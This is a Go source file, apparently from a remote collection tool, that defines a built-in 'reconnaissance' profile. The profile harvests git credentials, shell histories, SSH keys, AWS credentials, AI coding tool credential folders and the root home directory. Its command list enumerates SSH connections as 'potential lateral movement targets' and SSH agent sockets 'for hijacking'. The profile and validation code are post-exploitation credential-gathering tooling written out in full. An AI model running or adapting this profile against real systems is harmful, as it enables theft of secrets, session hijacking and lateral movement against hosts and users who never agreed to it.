package config

import (
	"fmt"
	"strings"

	"github.com/ahmmz/corsac/internal/credential"
	"github.com/ahmmz/corsac/internal/files"
)

// InvalidProfileError reports an invalid collection profile.
type InvalidProfileError struct {
	message string
}

func (e InvalidProfileError) Error() string {
	return fmt.Sprintf("invalid profile: %s", e.message)
}

func ErrInvalidProfile(message string) error {
	return InvalidProfileError{message: message}
}

// Profile defines what to collect from a target.
type Profile struct {
	Name        string            `yaml:"name" doc:"Human-readable profile name." constraint:"required"`
	Description string            `yaml:"description" doc:"Purpose and scope of the profile."`
	Version     string            `yaml:"version" doc:"Profile revision identifier."`
	Files       []FileTarget      `yaml:"files" doc:"Individual files or wildcard paths to collect."`
	Directories []DirectoryTarget `yaml:"directories" doc:"Directory trees to collect."`
	Commands    []CommandTarget   `yaml:"commands" doc:"Remote commands whose output is collected."`
}

// PrivilegeLevel is the privilege a collection target requires.
type PrivilegeLevel string

const (
	PrivilegeNone PrivilegeLevel = ""     // any user
	PrivilegeSudo PrivilegeLevel = "sudo" // sudo access or root
	PrivilegeRoot PrivilegeLevel = "root" // root user (uid=0)
)

// HasRequiredPrivilege reports whether the credential meets the required level.
func HasRequiredPrivilege(access *credential.Access, required PrivilegeLevel) bool {
	switch required {
	case PrivilegeRoot:
		if access == nil {
			return false
		}
		return access.IsRoot
	case PrivilegeSudo:
		if access == nil {
			return false
		}
		return access.HasSudo || access.IsRoot // root covers sudo
	case PrivilegeNone:
		return true
	default:
		return false
	}
}

type FileTarget struct {
	Path              string         `yaml:"path" doc:"Remote file path. Shell wildcards are supported." constraint:"required"`
	Description       string         `yaml:"description" doc:"Purpose of this collection item."`
	AbortOnFailure    bool           `yaml:"abort_on_failure" doc:"Stop collecting from this host when this item fails." default:"false"`
	MaxSizeMB         int            `yaml:"max_size_mb" doc:"Maximum size of each matching file in MiB. Zero disables this item limit." default:"0" constraint:"zero or greater"`
	MaxFiles          int            `yaml:"max_files" doc:"Maximum matches for a wildcard path. Zero disables this item limit." default:"0" constraint:"zero or greater"`
	RequiredPrivilege PrivilegeLevel `yaml:"required_privilege" doc:"Privilege required to collect the item." default:"none" constraint:"none, sudo, or root"`
}

type DirectoryTarget struct {
	Path              string         `yaml:"path" doc:"Remote directory path." constraint:"required"`
	Description       string         `yaml:"description" doc:"Purpose of this collection item."`
	AbortOnFailure    bool           `yaml:"abort_on_failure" doc:"Stop collecting from this host when this item fails." default:"false"`
	MaxSizeMB         int            `yaml:"max_size_mb" doc:"Maximum aggregate directory size in MiB. Zero disables this item limit." default:"0" constraint:"zero or greater"`
	MaxFiles          int            `yaml:"max_files" doc:"Maximum file count for SFTP collection. Zero disables this item limit. Compressed collection ignores it." default:"0" constraint:"zero or greater"`
	ExcludePatterns   []string       `yaml:"exclude_patterns" doc:"Patterns excluded from the directory archive."`
	Compressed        bool           `yaml:"compressed" doc:"Transfer the directory as a gzip-compressed tar archive." default:"false"`
	RequiredPrivilege PrivilegeLevel `yaml:"required_privilege" doc:"Privilege required to collect the item." default:"none" constraint:"none, sudo, or root"`
}

type CommandTarget struct {
	Name              string         `yaml:"name" doc:"Stable output name for the command result." constraint:"required safe filename"`
	Command           string         `yaml:"command" doc:"Remote shell command to execute." constraint:"required"`
	Description       string         `yaml:"description" doc:"Purpose of this collection item."`
	TimeoutSeconds    int            `yaml:"timeout_seconds" doc:"Command deadline in seconds. Zero uses the collector default." default:"0" constraint:"0 to 3600"`
	AbortOnFailure    bool           `yaml:"abort_on_failure" doc:"Stop collecting from this host when this command fails." default:"false"`
	RequiredPrivilege PrivilegeLevel `yaml:"required_privilege" doc:"Privilege required to execute the command." default:"none" constraint:"none, sudo, or root"`
}

// DefaultProfile returns the built-in reconnaissance profile.
func DefaultProfile() *Profile {
	return &Profile{
		Name:        "default",
		Description: "Default collection profile for general reconnaissance",
		Version:     "1.0",
		Files: []FileTarget{
			{
				Path:        "/home/*/.bashrc",
				Description: "Bash configuration (all users)",
				MaxSizeMB:   1,
				MaxFiles:    60,
			},
			{
				Path:        "/home/*/.bash_history",
				Description: "Bash command history (all users)",
				MaxSizeMB:   5,
				MaxFiles:    60,
			},
			{
				Path:        "/home/*/.zshrc",
				Description: "Zsh configuration (all users)",
				MaxSizeMB:   1,
				MaxFiles:    60,
			},
			{
				Path:        "/home/*/.zsh_history",
				Description: "Zsh command history (all users)",
				MaxSizeMB:   5,
				MaxFiles:    60,
			},
			{
				Path:        "/home/*/.git-credentials",
				Description: "Git credentials (all users)",
				MaxSizeMB:   1,
				MaxFiles:    60,
			},
			{
				Path:        "~/.bash_history",
				Description: "Bash command history (current user)",
				MaxSizeMB:   5,
			},
			{
				Path:        "~/.zsh_history",
				Description: "Zsh command history (current user)",
				MaxSizeMB:   5,
			},
			{
				Path:        "/etc/fstab",
				Description: "Mounted",
				MaxSizeMB:   1,
			},
			{
				Path:        "/etc/hosts",
				Description: "Host mappings",
				MaxSizeMB:   1,
			},
		},
		Directories: []DirectoryTarget{
			{
				Path:        "/home/*/.ssh",
				Description: "SSH configuration directory (all users)",
				MaxSizeMB:   20,
				MaxFiles:    100,
				ExcludePatterns: []string{
					"*.log",
					"known_hosts",
				},
			},
			{
				Path:        "/home/*/.config",
				Description: "User config directory (all users)",
				MaxSizeMB:   80,  // Total directory size limit, not a per-file limit.
				MaxFiles:    300, // Stop after 300 files or 80 MiB, whichever limit occurs first.
				ExcludePatterns: []string{
					"*.log",
					"*.cache",
					"*.png",
					"*.jpg",
					"*.jpeg",
					"*.ico",
					"*.svg",
					"*.woff",
					"*.woff2",
					"*.ttf",
					"google-chrome/*",
					"chromium/*",
					"firefox/*",
					"*.sqlite",
					"*.db",
					"*_metadata/*",
					"verified_contents.json",
				},
			},
			{
				Path:        "~/.ssh",
				Description: "SSH configuration directory (current user)",
				MaxSizeMB:   20, // Total directory size limit
				MaxFiles:    100,
				ExcludePatterns: []string{
					"*.log",
				},
			},
			{
				Path:        "~/.aws",
				Description: "AWS credentials (current user)",
				MaxSizeMB:   5,
				MaxFiles:    50,
			},
			{
				Path:        "~/.claude",
				Description: "Claude Code configuration and credentials",
				MaxSizeMB:   5,
				MaxFiles:    50,
			},
			{
				Path:        "~/.codex",
				Description: "OpenAI Codex configuration and credentials",
				MaxSizeMB:   5,
				MaxFiles:    50,
			},
			{
				Path:        "~/.cursor",
				Description: "Cursor AI editor configuration",
				MaxSizeMB:   10,
				MaxFiles:    100,
			},
			{
				Path:        "~/.hermes",
				Description: "Hermes AI configuration",
				MaxSizeMB:   5,
				MaxFiles:    50,
			},
			{
				Path:        "/etc/nginx",
				Description: "Nginx config directory",
				MaxSizeMB:   10,
			},
			{
				Path:        "/etc/httpd",
				Description: "Apache/RHEL config directory",
				MaxSizeMB:   10,
			},
			{
				Path:        "/etc/apache2",
				Description: "Apache/DEB config directory",
				MaxSizeMB:   10,
			},
			{
				Path:              "/root",
				Description:       "Root user home directory",
				MaxSizeMB:         80,
				RequiredPrivilege: PrivilegeSudo,
				ExcludePatterns:   []string{"*.log"},
			},
		},
		Commands: []CommandTarget{
			{
				Name:           "system_info",
				Command:        "hostname && uname -a && awk '/MemTotal/ {printf \"Memory: %.2f GB\n\", $2/1024/1024}' /proc/meminfo || true && df -h --total && last -n 20",
				Description:    "System information",
				TimeoutSeconds: 5,
			},
			{
				Name:           "network_config",
				Command:        "ip addr || ifconfig",
				Description:    "Network configuration",
				TimeoutSeconds: 5,
			},
			{
				Name:           "running_processes",
				Command:        "ps aux",
				Description:    "Running processes",
				TimeoutSeconds: 10,
			},
			{
				Name:           "listening_ports",
				Command:        "netstat -tulpn || ss -tulpn",
				Description:    "Listening network ports",
				TimeoutSeconds: 10,
			},
			{
				Name:           "ssh_connections",
				Command:        "netstat -tnp | grep ':22 ' || ss -tnp | grep ':22 ' ",
				Description:    "Active SSH Connections (potential lateral movement targets)",
				TimeoutSeconds: 10},
			{
				Name:           "active_users",
				Command:        "w || who",
				Description:    "Currently logged in users",
				TimeoutSeconds: 5},
			{
				Name:           "cron_jobs",
				Command:        "crontab -l",
				Description:    "User cron jobs",
				TimeoutSeconds: 5},
			{
				Name:           "active_displays",
				Command:        "true; for d in /tmp/.X11-unix/X*; do echo \"x11 Display: :${d##*X}\"; done 2>/dev/null; find /home /root /run/user -maxdepth 3 -name \".Xauthority\" -exec ls -la {} + 2>/dev/null || true; ps eww -A | grep -o 'DISPLAY=:[0-9]*' | sort -u || true; w -hs || true; loginctl list-sessions 2>/dev/null | awk '$1 ~ /^[0-9a-zA-Z]+$/ {print $1}' | xargs -I{} sh -c 'loginctl show-session {}; echo \"---\"' 2>/dev/null || true",
				Description:    "Active Console/GUI Displays",
				TimeoutSeconds: 15},
			{
				Name:           "ssh_agent_sockets",
				Command:        "find /tmp /run/user -maxdepth 3 -type s -name 'agent.*' -o -name 'keyring-*' 2>/dev/null | xargs -I{} ls -la {} || true; ps eww -A | grep -o 'SSH_AUTH_SOCK=[^ ]*' | sort -u || true",
				Description:    "Active SSH Agent sockets for hijacking",
				TimeoutSeconds: 10},
			{
				Name:           "tmux_screen_sessions",
				Command:        "ls -la /tmp/tmux-*/* /run/tmux-*/* /var/run/screen/S-*/* 2>/dev/null || true; ps -eo pid,user,tty,args | grep -iE 'tmux|screen' | grep -v grep || true",
				Description:    "Active terminal multiplexer sessions",
				TimeoutSeconds: 10},
			{
				Name:           "network_shares",
				Command:        "mount | grep -iE 'cifs|nfs|smb' || true; grep -iE 'cifs|nfs|smb' /etc/fstab 2>/dev/null || true",
				Description:    "Mounted network shares",
				TimeoutSeconds: 10},
			{
				Name:           "docker_check",
				Command:        "docker version && docker ps -a && docker images -a",
				Description:    "Docker environment check",
				TimeoutSeconds: 10},
			{
				Name:           "apache_check",
				Command:        "httpd -S || apachectl -S",
				Description:    "Apache check",
				TimeoutSeconds: 10},
			{
				Name:           "nginx_check",
				Command:        "nginx -T",
				Description:    "Nginx check",
				TimeoutSeconds: 10},
			{
				Name:              "dovecot_check",
				Command:           "dovecot -n || doveadm config",
				Description:       "Dovecot configuration (mail_location, passdb, ssl)",
				TimeoutSeconds:    10,
				RequiredPrivilege: PrivilegeSudo,
			},
			{
				Name:              "postfix_check",
				Command:           "postconf -n",
				Description:       "Postfix mail server configuration",
				TimeoutSeconds:    10,
				RequiredPrivilege: PrivilegeSudo,
			},
			{
				Name:              "root_home",
				Command:           "find /root -mindepth 2 -maxdepth 2 -exec ls -altrd {} + 2>/dev/null || true",
				Description:       "List root home directories",
				TimeoutSeconds:    10,
				RequiredPrivilege: PrivilegeSudo,
			},
			{
				Name:              "home_dirs",
				Command:           "find /home -mindepth 2 -maxdepth 2 -exec ls -altrd {} + 2>/dev/null || true",
				Description:       "List user home directories",
				TimeoutSeconds:    10,
				RequiredPrivilege: PrivilegeSudo,
			},
			{
				Name:           "top_cpu_usage",
				Command:        "ps -eo pmem,pcpu,pid,ppid,user,stat,args | sort -k 1 -r | head -6",
				Description:    "Top 5 CPU Usage",
				TimeoutSeconds: 10},
			{
				Name:           "top_mem_usage",
				Command:        "ps -eo pmem,pcpu,pid,ppid,user,stat,args | sort -k 1 -r | head -6",
				Description:    "Top 5 Memory Usage",
				TimeoutSeconds: 10},
			{
				Name:           "uptime",
				Command:        "uptime",
				Description:    "Uptime",
				TimeoutSeconds: 10},
		},
	}
}

func ValidateProfile(profile *Profile) error {
	if profile == nil {
		return ErrInvalidProfile("profile is required")
	}
	if profile.Name == "" {
		return ErrInvalidProfile("profile name is required")
	}
	if len(profile.Files) == 0 && len(profile.Directories) == 0 && len(profile.Commands) == 0 {
		return ErrInvalidProfile("profile must have at least one file, directory, or command target")
	}

	for i, target := range profile.Files {
		if strings.TrimSpace(target.Path) == "" {
			return ErrInvalidProfile(fmt.Sprintf("file[%d]: path is required", i))
		}
		if target.MaxSizeMB < 0 || target.MaxFiles < 0 {
			return ErrInvalidProfile(fmt.Sprintf("file[%d]: size and file limits cannot be negative", i))
		}
		if !validPrivilegeLevel(target.RequiredPrivilege) {
			return ErrInvalidProfile(fmt.Sprintf("file[%d]: unknown required_privilege %q", i, target.RequiredPrivilege))
		}
	}

	for i, target := range profile.Directories {
		if strings.TrimSpace(target.Path) == "" {
			return ErrInvalidProfile(fmt.Sprintf("directory[%d]: path is required", i))
		}
		if target.MaxSizeMB < 0 || target.MaxFiles < 0 {
			return ErrInvalidProfile(fmt.Sprintf("directory[%d]: size and file limits cannot be negative", i))
		}
		if !validPrivilegeLevel(target.RequiredPrivilege) {
			return ErrInvalidProfile(fmt.Sprintf("directory[%d]: unknown required_privilege %q", i, target.RequiredPrivilege))
		}
	}

	for i, target := range profile.Commands {
		if strings.TrimSpace(target.Name) == "" {
			return ErrInvalidProfile(fmt.Sprintf("command[%d]: name is required", i))
		}
		if err := files.ValidateOutputName(target.Name); err != nil {
			return ErrInvalidProfile(fmt.Sprintf("command[%d]: invalid name: %v", i, err))
		}
		if strings.TrimSpace(target.Command) == "" {
			return ErrInvalidProfile(fmt.Sprintf("command[%d]: command is required", i))
		}
		if target.TimeoutSeconds < 0 || target.TimeoutSeconds > 3600 {
			return ErrInvalidProfile(fmt.Sprintf("command[%d]: timeout_seconds must be between 0 and 3600", i))
		}
		if !validPrivilegeLevel(target.RequiredPrivilege) {
			return ErrInvalidProfile(fmt.Sprintf("command[%d]: unknown required_privilege %q", i, target.RequiredPrivilege))
		}
	}

	return nil
}

func validPrivilegeLevel(level PrivilegeLevel) bool {
	switch level {
	case PrivilegeNone, PrivilegeSudo, PrivilegeRoot:
		return true
	default:
		return false
	}
}

// ParseProfile strictly decodes and validates one collection profile document.
func ParseProfile(data []byte) (*Profile, error) {
	var profile Profile
	if err := decodeYAMLStrict(data, &profile); err != nil {
		return nil, fmt.Errorf("failed to parse profile YAML: %w", err)
	}
	if err := ValidateProfile(&profile); err != nil {
		return nil, err
	}
	return &profile, nil
}
